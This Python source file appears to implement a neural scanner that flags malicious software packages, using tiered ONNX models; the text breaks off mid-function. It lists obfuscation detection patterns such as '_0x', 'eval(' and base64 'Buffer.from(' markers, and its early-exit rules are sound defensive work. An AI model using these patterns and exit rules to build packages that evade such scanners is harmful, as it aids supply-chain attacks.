"""
PackGuard Stage 2 v7.1 — Speculative Two-Tier Neural Cascade Engine (`Nano-Scout` + `Beast-Verifier`),
Exact BPE Token Windowing, In-RAM Window Hash Cache, Prototype Bank & 18-Probe Self-Test.

Guarantees:
  - 100% Pure Neural verdicts (`rules_override: False`) — zero regex or allowlist verdict overrides.
  - Real ModernBERT BPE tokenizer (`tokenizers` Rust library) with exact `<= 512` token slicing.
  - Speculative Cascade:
      * Tier 1 (`Nano-Scout`, 4L x 384d fused RoPE): scans all package windows in milliseconds.
        Exits immediately on confident clean benign (`max_p < tau_scout_low`) OR non-obfuscated
        slam-dunk plaintext malware (`max_p >= tau_scout_high`), routing grey-zone and
        de-obfuscated/minified/hook packages to Tier 2.
      * Tier 2 (`Beast-Verifier`, 12L x 768d pretrained ModernBERT + `NeedleAttentionMIL` +
        `prototype_bank.npz`): verifies ambiguous, trojanized, `T4`, and `_0x` windows deeply.
  - Bounded in-RAM SHA-256 token-window cache (capped well below 3 GB total RSS).
"""

import argparse
import hashlib
import json
import math
import os
import sys
import time
from collections import OrderedDict
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

if "torch" not in sys.modules:
    os.environ["CUDA_VISIBLE_DEVICES"] = ""

V71_DIR = Path(__file__).resolve().parent
if str(V71_DIR) not in sys.path:
    sys.path.insert(0, str(V71_DIR))

import numpy as np
import onnxruntime as ort
from tokenizers import Tokenizer

from metrics_v7_1 import (
    PKG_TYPE_LABELS,
    TACTIC_LABELS,
    compute_prototype_similarity_features,
    risk_level_from_prob,
    score_package_mil_logit,
    score_package_with_mil_weights,
)
from record_builder import build_package_windows_with_meta, package_dir_to_record

DEFAULT_MODEL_DIR = V71_DIR / "model_int8"
DEFAULT_SCOUT_NAME = "packguard_v7_2_scout_int8.onnx"
DEFAULT_BEAST_NAME = "packguard_v7_2_beast_int8.onnx"
DEFAULT_TITAN_NAME = "packguard_v7_2_titan_int8.onnx"
DEFAULT_PROTO_NAME = "prototype_bank.npz"
DEFAULT_MAX_LENGTH = 512
DEFAULT_MAX_WINDOWS = 96


def _softmax_rows(logits: np.ndarray) -> np.ndarray:
    shifted = logits - np.max(logits, axis=-1, keepdims=True)
    exps = np.exp(shifted)
    return exps / np.sum(exps, axis=-1, keepdims=True)


def _sha256_file(path: Path) -> str:
    h = hashlib.sha256()
    with path.open("rb") as fh:
        for block in iter(lambda: fh.read(1 << 20), b""):
            h.update(block)
    return h.hexdigest()


def _is_obf_or_decoded_eval_window(win_text: str, win_meta_item: Dict[str, Any]) -> bool:
    """Routes `T4` / `eval(Buffer.from)` / `_0x` / `[DECODED_LITERALS]` / `[DECODED_PAYLOAD]` windows to deep Tier-2 inspection."""
    if win_meta_item.get("has_decoded") or "[DECODED_LITERALS]" in win_text[:240] or "[DECODED_PAYLOAD]" in win_text[:240]:
        return True
    if "_0x" in win_text or "atob(" in win_text or "eval(" in win_text:
        return True
    if "Buffer.from(" in win_text and ("base64" in win_text or "hex" in win_text or "Function(" in win_text):
        return True
    if "Function(" in win_text and ("fromCharCode" in win_text or "base64" in win_text or "hex" in win_text):
        return True
    return False


def _summarize_pkg_type(pt_logits: Optional[np.ndarray]) -> Tuple[str, float, List[Dict[str, Any]]]:
    if pt_logits is None or len(pt_logits) == 0 or pt_logits.shape[1] < len(PKG_TYPE_LABELS):
        return "utility_library", 0.0, []
    probs = _softmax_rows(pt_logits[:, : len(PKG_TYPE_LABELS)]).mean(axis=0)
    order = np.argsort(probs)[::-1]
    top3 = [{"type": PKG_TYPE_LABELS[int(i)], "confidence": round(float(probs[int(i)]), 4)} for i in order[:3]]
    top_i = int(order[0])
    return PKG_TYPE_LABELS[top_i], round(float(probs[top_i]), 4), top3


class _BoundedWindowCache:
    """In-RAM LRU cache of token-window inference outputs capped at `max_entries`."""

    def __init__(self, max_entries: int = 32_000):
        self.max_entries = max_entries
        self._store: "OrderedDict[Tuple[str, bytes], Tuple[np.ndarray, Optional[np.ndarray], Optional[np.ndarray], Optional[np.ndarray]]]" = OrderedDict()

    @staticmethod
    def key_for(model_tag: str, token_ids: List[int]) -> Tuple[str, bytes]:
        arr = np.asarray(token_ids, dtype=np.int32)
        return (model_tag, hashlib.blake2b(arr.tobytes(), digest_size=16).digest())

    def get(self, key: Tuple[str, bytes]) -> Optional[Tuple[np.ndarray, Optional[np.ndarray], Optional[np.ndarray], Optional[np.ndarray]]]:
        val = self._store.get(key)
        if val is not None:
            self._store.move_to_end(key)
        return val

    def put(self, key: Tuple[str, bytes], val: Tuple[np.ndarray, Optional[np.ndarray], Optional[np.ndarray], Optional[np.ndarray]]) -> None:
        self._store[key] = val
        self._store.move_to_end(key)
        if len(self._store) > self.max_entries:
            self._store.popitem(last=False)


class PackGuardStage2Model:
    """
    Pure neural Two-Tier Speculative Cascade (`Nano-Scout` + `Beast-Verifier`) CPU ONNX filter.
    Drop-in compatible with `packguard-cli --stage2` and `stage2_scan_folder.py`.
    """

    def __init__(
        self,
        model_dir: Optional[Path] = None,
        threshold: Optional[float] = None,
        threads: int = 4,
        max_length: int = DEFAULT_MAX_LENGTH,
        max_windows: int = DEFAULT_MAX_WINDOWS,
        enable_cache: bool = True,
        cache_max_entries: int = 128_000,
    ):
        self.model_dir = Path(model_dir) if model_dir is not None else DEFAULT_MODEL_DIR
        self.max_length = int(max_length)
        self.max_windows = int(max_windows)
        self.threads = max(1, int(threads))
        self._cache = _BoundedWindowCache(cache_max_entries) if enable_cache else None

        tok_path = self._resolve_tokenizer_path(self.model_dir)
        self.tokenizer_path = tok_path
        self.tokenizer = Tokenizer.from_file(str(tok_path))
        # Keep tokenizer untruncated during full-file encoding in `build_package_windows_with_meta`
        # so multi-window files are sliced into exact <=512 token windows instead of chopped at token 512.
        self.tokenizer.no_truncation()
        pad_id = self.tokenizer.token_to_id("[PAD]")
        self.pad_id = int(pad_id) if pad_id is not None else 50283
        self.tokenizer.no_padding()

        scout_path, beast_path = self._resolve_cascade_paths(self.model_dir)
        self.scout_path = scout_path
        self.beast_path = beast_path
        self.onnx_path = beast_path if beast_path is not None else scout_path
        assert self.onnx_path is not None

        self.scout_session = self._make_session(scout_path) if scout_path is not None else None
        self.beast_session = self._make_session(beast_path) if beast_path is not None else None
        if self.scout_session is None:
            self.scout_session = self.beast_session
            self.scout_path = self.beast_path

        assert self.scout_session is not None
        self.scout_inputs = [i.name for i in self.scout_session.get_inputs()]
        self.scout_outputs = [o.name for o in self.scout_session.get_outputs()]
        self.scout_has_tactic = len(self.scout_outputs) >= 2

        if self.beast_session is not None and self.beast_session is not self.scout_session:
            self.beast_inputs = [i.name for i in self.beast_session.get_inputs()]
            self.beast_outputs = [o.name for o in self.beast_session.get_outputs()]
            self.has_tactic_head = len(self.beast_outputs) >= 2
            self.has_win_emb = len(self.beast_outputs) >= 3
        else:
            self.beast_session = self.scout_session
            self.beast_inputs = self.scout_inputs
            self.beast_outputs = self.scout_outputs
            self.has_tactic_head = self.scout_has_tactic
            self.has_win_emb = len(self.beast_outputs) >= 3

        self.session = self.beast_session
        self.input_names = self.beast_inputs
        self.output_names = self.beast_outputs

        self.proto_bank = self._load_proto_bank(self.model_dir)
        cal = self._load_calibration(threshold)
        self.threshold = float(cal["threshold"])
        self.mil_cfg = cal.get("mil_aggregator")
        cascade_cfg = cal.get("cascade") or {}
        self.max_windows = int(cascade_cfg.get("max_windows", max_windows))
        self.max_k_beast = int(cascade_cfg.get("max_k_beast", 12))
        self.cascade_enabled = bool(
            cascade_cfg.get("enabled", True) and self.scout_session is not self.beast_session
        )
        self.tau_scout_low = float(cascade_cfg.get("tau_scout_low", 0.015))
        self.tau_scout_high = float(cascade_cfg.get("tau_scout_high", 1.01))
        self.scout_low_margin = float(cascade_cfg.get("scout_low_margin", -999.0))
        self.scout_high_margin = float(cascade_cfg.get("scout_high_margin", 999.0))
        self.scout_temp = float(cascade_cfg.get("scout_temperature", 1.0))
        self.scout_bias = float(cascade_cfg.get("scout_bias", 0.0))

        self.tier3_cfg = cascade_cfg.get("tier3") or {}
        titan_path = self._resolve_titan_path(self.model_dir)
        self.titan_path = titan_path
        self.titan_session: Optional[ort.InferenceSession] = None
        self.titan_inputs: List[str] = []
        self.titan_outputs: List[str] = []
        if titan_path is not None and titan_path != self.beast_path and titan_path != self.scout_path:
            titan_arena = bool(self.tier3_cfg.get("titan_cpu_mem_arena", True))
            self.titan_session = self._make_session(titan_path, enable_mem_arena=titan_arena)
            self.titan_inputs = [i.name for i in self.titan_session.get_inputs()]
            self.titan_outputs = [o.name for o in self.titan_session.get_outputs()]
        self.tier3_enabled = bool(self.tier3_cfg.get("enabled", False) and self.titan_session is not None)
        self.judge_low = float(self.tier3_cfg.get("judge_low", 0.06))
        self.judge_high = float(self.tier3_cfg.get("judge_high", 0.94))
        self.max_k_judge = int(self.tier3_cfg.get("max_k_judge", 4))

    def _make_session(self, onnx_path: Path, enable_mem_arena: bool = True) -> ort.InferenceSession:
        sess_opts = ort.SessionOptions()
        sess_opts.intra_op_num_threads = self.threads
        sess_opts.inter_op_num_threads = 1
        sess_opts.enable_cpu_mem_arena = bool(enable_mem_arena)
        sess_opts.enable_mem_pattern = True
        sess_opts.graph_optimization_level = ort.GraphOptimizationLevel.ORT_ENABLE_ALL
        return ort.InferenceSession(
            str(onnx_path),
            sess_options=sess_opts,
            providers=["CPUExecutionProvider"],
        )

    @staticmethod
    def _resolve_titan_path(model_dir: Path) -> Optional[Path]:
        if model_dir.is_file():
            return None
        tp = model_dir / DEFAULT_TITAN_NAME
        if tp.is_file():
            return tp
        for p in sorted(model_dir.glob("*titan*.onnx")):
            return p
        return None

    @staticmethod
    def _resolve_cascade_paths(model_dir: Path) -> Tuple[Optional[Path], Optional[Path]]:
        if model_dir.is_file() and model_dir.suffix == ".onnx":
            return None, model_dir
        scout_p = model_dir / DEFAULT_SCOUT_NAME
        beast_p = model_dir / DEFAULT_BEAST_NAME
        if scout_p.is_file() and beast_p.is_file():
            return scout_p, beast_p
        if beast_p.is_file():
            return None, beast_p
        if scout_p.is_file():
            return scout_p, None
        onnx_files = sorted(p for p in model_dir.glob("*.onnx") if "titan" not in p.name.lower()) if model_dir.is_dir() else []
        if len(onnx_files) >= 2:
            sc = [p for p in onnx_files if "scout" in p.name.lower()]
            bs = [p for p in onnx_files if "beast" in p.name.lower()]
            return (sc[0] if sc else onnx_files[0]), (bs[0] if bs else onnx_files[-1])
        if onnx_files:
            return None, onnx_files[0]
        raise FileNotFoundError(
            f"No Stage 2 v7.1 ONNX model found in {model_dir}. "
            f"Run install_model.sh / install_model.ps1 or pass --model-dir."
        )

    @staticmethod
    def _resolve_tokenizer_path(model_dir: Path) -> Path:
        search_dirs = [
            model_dir if model_dir.is_dir() else model_dir.parent,
            V71_DIR / "model_int8",
            V71_DIR / "checkpoints",
            V71_DIR.parent / "v7" / "model_int8",
            V71_DIR.parent / "v6" / "model_int8",
        ]
        for d in search_dirs:
            cand = d / "tokenizer.json"
            if cand.is_file():
                return cand
        raise FileNotFoundError(
            f"Real ModernBERT tokenizer.json not found in {model_dir}. "
            f"Stage 2 v7.1 strictly requires the real ModernBERT tokenizer."
        )

    @staticmethod
    def _load_proto_bank(model_dir: Path) -> Optional[Dict[str, np.ndarray]]:
        base_dir = model_dir if model_dir.is_dir() else model_dir.parent
        for cand in (base_dir / DEFAULT_PROTO_NAME, V71_DIR / "model_int8" / DEFAULT_PROTO_NAME):
            if cand.is_file():
                try:
                    data = np.load(str(cand))
                    out = {
                        "P_mal": np.asarray(data["P_mal"], dtype=np.float32),
                        "P_ben": np.asarray(data["P_ben"], dtype=np.float32),
                    }
                    if "T_mal" in data and "T_ben" in data:
                        out["T_mal"] = np.asarray(data["T_mal"], dtype=np.float32)
                        out["T_ben"] = np.asarray(data["T_ben"], dtype=np.float32)
                    return out
                except Exception:
                    pass
        return None

    def _load_calibration(self, override: Optional[float]) -> Dict[str, Any]:
        out: Dict[str, Any] = {"threshold": 0.50, "mil_aggregator": None, "cascade": {}}
        base_dir = self.model_dir if self.model_dir.is_dir() else self.model_dir.parent
        for cand in (base_dir / "best_threshold.json", V71_DIR / "best_threshold.json"):
            if cand.is_file():
                try:
                    data = json.loads(cand.read_text(encoding="utf-8"))
                    for key in ("threshold", "best_threshold", "optimal_threshold"):
                        if key in data:
                            out["threshold"] = float(data[key])
                            break
                    if isinstance(data.get("mil_aggregator"), dict):
                        out["mil_aggregator"] = data["mil_aggregator"]
                    if isinstance(data.get("cascade"), dict):
                        out["cascade"] = data["cascade"]
                    break
                except Exception:
                    pass
        if override is not None:
            out["threshold"] = float(override)
        return out

    def _run_onnx_tokens_batch(
        self,
        session: ort.InferenceSession,
        model_tag: str,
        input_names: List[str],
        output_names: List[str],
        token_ids_list: List[List[int]],
        batch_size: int = 24,
        include_tactics: bool = True,
        include_emb: bool = False,
        include_pkg_type: bool = True,
    ) -> Tuple[np.ndarray, Optional[np.ndarray], Optional[np.ndarray], Optional[np.ndarray]]:
        n = len(token_ids_list)
        out_set = set(output_names)
        want_tac = bool(include_tactics and ("tactic_logits" in out_set or len(output_names) >= 2))
        want_pt = bool(include_pkg_type and ("pkg_type_logits" in out_set))
        want_emb = bool(include_emb and ("win_emb" in out_set))
        if n == 0:
            return (
                np.zeros((0, 2), dtype=np.float32),
                (np.zeros((0, 8), dtype=np.float32) if want_tac else None),
                (np.zeros((0, 64), dtype=np.float32) if want_emb else None),
                (np.zeros((0, len(PKG_TYPE_LABELS)), dtype=np.float32) if want_pt else None),
            )

        bin_out = np.empty((n, 2), dtype=np.float32)
        tac_out = np.empty((n, 8), dtype=np.float32) if want_tac else None
        emb_out = np.empty((n, 64), dtype=np.float32) if want_emb else None
        pt_out = np.empty((n, len(PKG_TYPE_LABELS)), dtype=np.float32) if want_pt else None

        miss_idx: List[int] = []
        miss_keys: List[Optional[Tuple[str, bytes]]] = []
        for idx, ids in enumerate(token_ids_list):
            if self._cache is not None:
                k = self._cache.key_for(model_tag, ids)
                hit = self._cache.get(k)
                if (
                    hit is not None
                    and (not want_tac or hit[1] is not None)
                    and (not want_emb or hit[2] is not None)
                    and (not want_pt or hit[3] is not None)
                ):
                    bin_out[idx] = hit[0]
                    if want_tac and tac_out is not None and hit[1] is not None:
                        tac_out[idx] = hit[1]
                    if want_emb and emb_out is not None and hit[2] is not None:
                        emb_out[idx] = hit[2]
                    if want_pt and pt_out is not None and hit[3] is not None:
                        pt_out[idx] = hit[3]
                    continue
                miss_keys.append(k)
            else:
                miss_keys.append(None)
            miss_idx.append(idx)

        if not miss_idx:
            return bin_out, tac_out, emb_out, pt_out

        req_outputs = [output_names[0]]
        tac_name = "tactic_logits" if "tactic_logits" in out_set else (output_names[1] if len(output_names) >= 2 else "")
        if want_tac and tac_name:
            req_outputs.append(tac_name)
        if want_pt:
            req_outputs.append("pkg_type_logits")
        if want_emb:
            req_outputs.append("win_emb")
        pos_map = {nm: pos for pos, nm in enumerate(req_outputs)}

        order = sorted(miss_idx, key=lambda i: len(token_ids_list[i]))
        for start in range(0, len(order), batch_size):
            batch_idx = order[start : start + batch_size]
            bsz = len(batch_idx)
            max_len = max(2, min(self.max_length, max(len(token_ids_list[i]) for i in batch_idx)))

            input_ids = np.full((bsz, max_len), self.pad_id, dtype=np.int64)
            attention_mask = np.zeros((bsz, max_len), dtype=np.int64)
            for row, orig_i in enumerate(batch_idx):
                ids = token_ids_list[orig_i]
                L = min(len(ids), max_len)
                input_ids[row, :L] = ids[:L]
                attention_mask[row, :L] = 1

            ort_inputs = {input_names[0]: input_ids, input_names[1]: attention_mask}
            outputs = session.run(req_outputs, ort_inputs)
            b_logits = outputs[0]
            t_logits = outputs[pos_map[tac_name]] if (want_tac and tac_name in pos_map) else None
            p_logits = outputs[pos_map["pkg_type_logits"]] if (want_pt and "pkg_type_logits" in pos_map) else None
            w_embs = outputs[pos_map["win_emb"]] if (want_emb and "win_emb" in pos_map) else None

            key_map = {orig_i: k for orig_i, k in zip(miss_idx, miss_keys)}
            for row, orig_i in enumerate(batch_idx):
                b_row = b_logits[row]
                t_row = t_logits[row] if t_logits is not None else None
                e_row = w_embs[row] if w_embs is not None else None
                p_row = p_logits[row] if p_logits is not None else None
                bin_out[orig_i] = b_row
                if want_tac and tac_out is not None and t_row is not None:
                    tac_out[orig_i] = t_row
                if want_emb and emb_out is not None and e_row is not None:
                    emb_out[orig_i] = e_row
                if want_pt and pt_out is not None and p_row is not None:
                    pt_out[orig_i] = p_row
                c_key = key_map.get(orig_i)
                if self._cache is not None and c_key is not None:
                    self._cache.put(
                        c_key,
                        (
                            b_row.copy(),
                            None if t_row is None else t_row.copy(),
                            None if e_row is None else e_row.copy(),
                            None if p_row is None else p_row.copy(),
                        ),
                    )

        return bin_out, tac_out, emb_out, pt_out

    def _ensure_token_ids(
        self, windows: List[str], win_meta: List[Dict[str, Any]]
    ) -> List[List[int]]:
        if win_meta and len(win_meta) == len(windows) and all("token_ids" in m for m in win_meta):
            return [m["token_ids"][: self.max_length] for m in win_meta]
        encs = self.tokenizer.encode_batch(windows)
        return [e.ids[: self.max_length] for e in encs]

    def _score_windows_logits_batch(
        self,
        texts: List[str],
        batch_size: int = 24,
        include_tactics: bool = False,
        use_scout: bool = False,
    ) -> Tuple[np.ndarray, Optional[np.ndarray]]:
        if not texts:
            return np.zeros((0, 2), dtype=np.float32), (np.zeros((0, 8), dtype=np.float32) if include_tactics else None)
        encs = self.tokenizer.encode_batch(texts)
        tok_ids = [e.ids[: self.max_length] for e in encs]
        sess = self.scout_session if use_scout else self.beast_session
        in_names = self.scout_inputs if use_scout else self.beast_inputs
        out_names = self.scout_outputs if use_scout else self.beast_outputs
        tag = "scout" if use_scout else "beast"
        assert sess is not None
        b, t, _, _ = self._run_onnx_tokens_batch(
            sess, tag, in_names, out_names, tok_ids,
            batch_size=batch_size, include_tactics=include_tactics, include_emb=False, include_pkg_type=False,
        )
        return b, t

    def _scout_prob_from_logits(self, s_logits: np.ndarray) -> float:
        lg = float(np.max(s_logits[:, 1] - s_logits[:, 0]))
        z = max(-30.0, min(30.0, (lg - self.scout_bias) / max(self.scout_temp, 1e-3)))
        return float(1.0 / (1.0 + math.exp(-z)))

    def _select_tier3_indices(
        self,
        beast_logits: np.ndarray,
        windows: List[str],
        win_meta: List[Dict[str, Any]],
        max_k: int = 4,
    ) -> List[int]:
        w = len(windows)
        if w <= max_k:
            return list(range(w))
        margins = beast_logits[:, 1] - beast_logits[:, 0]
        ranked = sorted(range(w), key=lambda i: float(margins[i]), reverse=True)
        chosen: List[int] = list(ranked[: min(2, max_k)])
        for idx in ranked:
            if len(chosen) >= max_k:
                break
            if idx not in chosen and (
                win_meta[idx].get("is_install") or _is_obf_or_decoded_eval_window(windows[idx], win_meta[idx])
            ):
                chosen.append(idx)
        for idx in ranked:
            if len(chosen) >= max_k:
                break
            if idx not in chosen:
                chosen.append(idx)
        return sorted(chosen)

    def _fuse_tier3_prob(
        self,
        beast_prob: float,
        t_bin: np.ndarray,
        t_emb: Optional[np.ndarray],
    ) -> float:
        p_clip = min(1.0 - 1e-6, max(1e-6, float(beast_prob)))
        z_beast = math.log(p_clip / (1.0 - p_clip))
        tm = np.sort((t_bin[:, 1] - t_bin[:, 0]).astype(np.float64))[::-1]
        t_top1 = float(tm[0])
        t_top2 = float(tm[1]) if len(tm) >= 2 else t_top1
        t_pdiff = 0.0
        if t_emb is not None and self.proto_bank and "T_mal" in self.proto_bank and "T_ben" in self.proto_bank:
            t_proto_only = {"P_mal": self.proto_bank["T_mal"], "P_ben": self.proto_bank["T_ben"]}
            pf = compute_prototype_similarity_features(t_emb, t_proto_only)
            t_pdiff = float(np.max(pf[:, 4]))
        cfg = self.tier3_cfg
        z_fuse = (
            float(cfg.get("w_beast", 0.5)) * z_beast
            + float(cfg.get("w_titan_top1", 0.5)) * t_top1
            + float(cfg.get("w_titan_top2", 0.0)) * t_top2
            + float(cfg.get("w_titan_proto_diff", 0.0)) * t_pdiff
            + float(cfg.get("fuse_bias", 0.0))
        )
        cal_z = (z_fuse - float(cfg.get("cal_bias", 0.0))) / max(float(cfg.get("cal_temp", 1.0)), 1e-3)
        cal_z = max(-30.0, min(30.0, cal_z))
        return float(1.0 / (1.0 + math.exp(-cal_z)))

    def _select_tier2_indices(
        self,
        scout_logits: np.ndarray,
        windows: List[str],
        win_meta: List[Dict[str, Any]],
        max_k: int = 10,
    ) -> List[int]:
        w = len(windows)
        if w <= max_k:
            return list(range(w))
        margins = scout_logits[:, 1] - scout_logits[:, 0]
        ranked = sorted(range(w), key=lambda i: float(margins[i]), reverse=True)
        chosen: List[int] = []
        # Reserve top-4 highest-risk Scout windows first so an obfuscated needle at the tail is never evicted
        for idx in ranked[: min(4, max_k)]:
            chosen.append(idx)
        for idx in ranked:
            if len(chosen) >= max_k:
                break
            if idx not in chosen and (
                idx == 0 or win_meta[idx].get("is_install") or _is_obf_or_decoded_eval_window(windows[idx], win_meta[idx])
            ):
                chosen.append(idx)
        for idx in ranked:
            if len(chosen) >= max_k:
                break
            if idx not in chosen:
                chosen.append(idx)
        return sorted(chosen)

    def predict_record_detailed(self, record: Dict[str, Any], batch_size: int = 24) -> Dict[str, Any]:
        t0 = time.perf_counter()
        windows, win_meta = build_package_windows_with_meta(
            record, max_windows=self.max_windows, tokenizer=self.tokenizer, max_seq_tokens=self.max_length
        )
        if not windows:
            return {
                "flagged": False,
                "is_harmful": False,
                "prob": 0.0,
                "threat_percent": 0.0,
                "risk_level": "SAFE",
                "raw_max_prob": 0.0,
                "package_type": "utility_library",
                "package_type_confidence": 0.0,
                "package_type_top3": [],
                "predicted_tactic": "benign",
                "top_window_file": "",
                "ast_decoded_literals": False,
                "window_probs": [],
                "num_windows": 0,
                "tier_used": "empty",
                "latency_ms": round((time.perf_counter() - t0) * 1000.0, 3),
                "engine": "ONNX CPUExecutionProvider (v7.1 Speculative Cascade + BPE Token Slicing)",
            }

        token_ids = self._ensure_token_ids(windows, win_meta)
        any_decoded = any(m.get("has_decoded") for m in win_meta)
        any_obf = any(_is_obf_or_decoded_eval_window(w, m) for w, m in zip(windows, win_meta))
        any_inst = any(m.get("is_install") for m in win_meta)

        if self.cascade_enabled:
            assert self.scout_session is not None
            s_bin, s_tac, _, s_pt = self._run_onnx_tokens_batch(
                self.scout_session, "scout", self.scout_inputs, self.scout_outputs,
                token_ids, batch_size=batch_size, include_tactics=True, include_emb=False, include_pkg_type=True,
            )
            s_probs = _softmax_rows(s_bin)[:, 1]
            s_max = float(np.max(s_probs))
            s_max_margin = float(np.max(s_bin[:, 1] - s_bin[:, 0]))

            # Tier-1 Confident Benign Exit (NEVER exits obfuscated/decoded or install-hook pkgs)
            is_clean_exit = (
                (s_max_margin < self.scout_low_margin)
                if self.scout_low_margin > -900.0
                else (s_max < self.tau_scout_low)
            )
            if is_clean_exit and not any_obf and not any_inst:
                p_exit = float(max(0.0, min(self.threshold - 1e-4, self._scout_prob_from_logits(s_bin))))
                top_idx = int(np.argmax(s_probs))
                pt_name, pt_conf, pt_top3 = _summarize_pkg_type(s_pt)
                return {
                    "flagged": False,
                    "is_harmful": False,
                    "prob": round(p_exit, 6),
                    "threat_percent": round(p_exit * 100.0, 2),
                    "risk_level": risk_level_from_prob(p_exit),
                    "raw_max_prob": round(s_max, 6),
                    "package_type": pt_name,
                    "package_type_confidence": pt_conf,
                    "package_type_top3": pt_top3,
                    "predicted_tactic": "benign",
                    "top_window_file": win_meta[top_idx]["file"],
                    "ast_decoded_literals": bool(any_decoded),
                    "window_probs": [round(float(p), 6) for p in s_probs],
                    "num_windows": len(windows),
                    "tier_used": "tier1_scout_benign",
                    "latency_ms": round((time.perf_counter() - t0) * 1000.0, 3),
                    "engine": "ONNX CPUExecutionProvider (v7.1 Speculative Cascade)",
                }

            # Tier-1 Slam-Dunk Plaintext Malware Exit (NEVER bypasses Beast when `T4` / `_0x` or tiny snippet is present)
            top_idx = int(np.argmax(s_probs))
            is_mal_exit = (
                (s_max_margin >= self.scout_high_margin or s_max >= self.tau_scout_high)
                if self.scout_high_margin < 900.0
                else (s_max >= self.tau_scout_high)
            )
            if is_mal_exit and not any_obf and len(token_ids[top_idx]) >= 32:
                p_exit = float(min(1.0, max(self.threshold, self._scout_prob_from_logits(s_bin))))
                pt_name, pt_conf, pt_top3 = _summarize_pkg_type(s_pt)
                tactic_name = "install_hook_exec" if win_meta[top_idx].get("is_install") else "malicious_behavior"
                if s_tac is not None and len(s_tac) > top_idx:
                    non_ben = int(np.argmax(s_tac[top_idx, 1:])) + 1
                    tactic_name = TACTIC_LABELS[non_ben] if non_ben < len(TACTIC_LABELS) else tactic_name
                return {
                    "flagged": True,
                    "is_harmful": True,
                    "prob": round(p_exit, 6),
                    "threat_percent": round(p_exit * 100.0, 2),
                    "risk_level": risk_level_from_prob(p_exit),
                    "raw_max_prob": round(s_max, 6),
                    "package_type": pt_name,
                    "package_type_confidence": pt_conf,
                    "package_type_top3": pt_top3,
                    "predicted_tactic": tactic_name,
                    "top_window_file": win_meta[top_idx]["file"],
                    "ast_decoded_literals": bool(any_decoded),
                    "window_probs": [round(float(p), 6) for p in s_probs],
                    "num_windows": len(windows),
                    "tier_used": "tier1_scout_malware",
                    "latency_ms": round((time.perf_counter() - t0) * 1000.0, 3),
                    "engine": "ONNX CPUExecutionProvider (v7.1 Speculative Cascade)",
                }

            # Speculative Top-1 Beast Confirm on single high-probability plaintext candidates
            top1_idx = int(np.argmax(s_bin[:, 1] - s_bin[:, 0]))
            if len(windows) > 1 and s_max >= 0.85 and not any_obf:
                assert self.beast_session is not None
                b1, t1, e1, pt1 = self._run_onnx_tokens_batch(
                    self.beast_session, "beast", self.beast_inputs, self.beast_outputs,
                    [token_ids[top1_idx]], batch_size=1, include_tactics=True, include_emb=True, include_pkg_type=True,
                )
                p1 = score_package_with_mil_weights(
                    b1, [win_meta[top1_idx]], self.mil_cfg, tac_logits=t1, win_emb=e1, proto_bank=self.proto_bank, pkg_type_logits=pt1
                )
                if p1 >= 0.94:
                    pt_name, pt_conf, pt_top3 = _summarize_pkg_type(pt1)
                    tactic_name = "malicious_behavior"
                    if t1 is not None:
                        non_ben = int(np.argmax(t1[0, 1:])) + 1
                        tactic_name = TACTIC_LABELS[non_ben]
                    return {
                        "flagged": True,
                        "is_harmful": True,
                        "prob": round(float(p1), 6),
                        "threat_percent": round(float(p1) * 100.0, 2),
                        "risk_level": risk_level_from_prob(p1),
                        "raw_max_prob": round(float(_softmax_rows(b1)[0, 1]), 6),
                        "package_type": pt_name,
                        "package_type_confidence": pt_conf,
                        "package_type_top3": pt_top3,
                        "predicted_tactic": tactic_name,
                        "top_window_file": win_meta[top1_idx]["file"],
                        "ast_decoded_literals": bool(any_decoded),
                        "window_probs": [round(float(_softmax_rows(b1)[0, 1]), 6)],
                        "num_windows": len(windows),
                        "tier_used": "tier2_beast_top1",
                        "latency_ms": round((time.perf_counter() - t0) * 1000.0, 3),
                        "engine": "ONNX CPUExecutionProvider (v7.1 Speculative Cascade)",
                    }

            sel_idx = self._select_tier2_indices(s_bin, windows, win_meta, max_k=self.max_k_beast)
            sub_toks = [token_ids[i] for i in sel_idx]
            sub_meta = [win_meta[i] for i in sel_idx]
            sub_wins = [windows[i] for i in sel_idx]
            tier_name = "tier2_beast_mil"
        else:
            sub_toks = token_ids[: self.max_k_beast]
            sub_meta = win_meta[: self.max_k_beast]
            sub_wins = windows[: self.max_k_beast]
            tier_name = "single_tier_beast"

        assert self.beast_session is not None
        bin_logits, tac_logits, win_embs, pt_logits = self._run_onnx_tokens_batch(
            self.beast_session, "beast", self.beast_inputs, self.beast_outputs,
            sub_toks, batch_size=batch_size, include_tactics=True, include_emb=True, include_pkg_type=True,
        )
        win_probs = _softmax_rows(bin_logits)[:, 1]
        pkg_prob = score_package_with_mil_weights(
            bin_logits, sub_meta, self.mil_cfg, tac_logits=tac_logits, win_emb=win_embs, proto_bank=self.proto_bank, pkg_type_logits=pt_logits
        )

        # Tier-3 Titan-Judge escalation ONLY on borderline Tier-2 packages
        if self.tier3_enabled and self.titan_session is not None and self.judge_low <= pkg_prob <= self.judge_high:
            sel_j = self._select_tier3_indices(bin_logits, sub_wins, sub_meta, max_k=self.max_k_judge)
            j_toks = [sub_toks[i] for i in sel_j]
            t_bin, t_tac, t_emb, t_pt = self._run_onnx_tokens_batch(
                self.titan_session, "titan", self.titan_inputs, self.titan_outputs,
                j_toks, batch_size=batch_size, include_tactics=True, include_emb=True, include_pkg_type=True,
            )
            pkg_prob = self._fuse_tier3_prob(pkg_prob, t_bin, t_emb)
            tier_name = "tier3_titan_judge"
            if t_pt is not None:
                pt_logits = t_pt
            if t_tac is not None and len(t_tac) > 0:
                t_probs = _softmax_rows(t_bin)[:, 1]
                win_probs = t_probs
                bin_logits = t_bin
                tac_logits = t_tac
                sub_meta = [sub_meta[i] for i in sel_j]
        flagged = bool(pkg_prob >= self.threshold)
        pt_name, pt_conf, pt_top3 = _summarize_pkg_type(pt_logits)

        top_idx = int(np.argmax(win_probs))
        top_file = sub_meta[top_idx]["file"] if top_idx < len(sub_meta) else "index.js"
        tactic_name = "benign"
        if flagged:
            if tac_logits is not None and len(tac_logits) > top_idx:
                non_ben = int(np.argmax(tac_logits[top_idx, 1:])) + 1
                tactic_name = TACTIC_LABELS[non_ben] if non_ben < len(TACTIC_LABELS) else "malicious_behavior"
            else:
                tactic_name = "install_hook_exec" if sub_meta[top_idx].get("is_install") else "malicious_behavior"

        return {
            "flagged": flagged,
            "is_harmful": flagged,
            "prob": round(float(pkg_prob), 6),
            "threat_percent": round(float(pkg_prob) * 100.0, 2),
            "risk_level": risk_level_from_prob(pkg_prob),
            "raw_max_prob": round(float(np.max(win_probs)), 6),
            "package_type": pt_name,
